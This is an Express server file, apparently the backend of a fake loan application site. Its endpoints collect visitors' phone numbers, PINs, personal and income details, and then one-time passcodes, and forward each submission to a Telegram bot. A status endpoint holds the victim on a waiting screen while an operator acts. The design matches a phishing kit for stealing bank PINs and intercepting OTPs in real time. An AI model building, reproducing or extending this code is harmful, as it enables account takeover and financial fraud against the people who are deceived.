// server.js
require('dotenv').config();
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const { sessions } = require('./db');
const { sendApplicationToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/submit-pin', async (req, res) => {
    try {
        const { amount, term, phone, pin, email, firstName, lastName, loanType, purpose, employmentStatus, annualIncome } = req.body;
        const sessionId = uuidv4();

        sessions.set(sessionId, {
            amount, term, phone, pin, email, firstName, lastName, loanType, purpose, employmentStatus, annualIncome,
            status: 'PENDING_APPROVAL',
            createdAt: Date.now()
        });

        setTimeout(() => {
            const session = sessions.get(sessionId);
            if (session && session.status === 'PENDING_APPROVAL') {
                session.status = 'EXPIRED';
            }
        }, 5 * 60 * 1000);

        await sendApplicationToTelegram(sessionId, sessions.get(sessionId));
        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send to Telegram" });
    }
});

app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) {
            return res.status(404).json({ success: false, error: 'Session not found' });
        }

        session.otp = otp;
        session.status = 'PENDING_OTP_VERIFICATION';

        await sendOtpToTelegram(sessionId, otp);
        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM OTP ERROR:", error.message);
        res.status(500).json({ success: false, error: "Failed to send OTP to Telegram" });
    }
});

app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    if (!session) {
        return res.status(404).json({ success: false, error: 'Session not found' });
    }
    res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});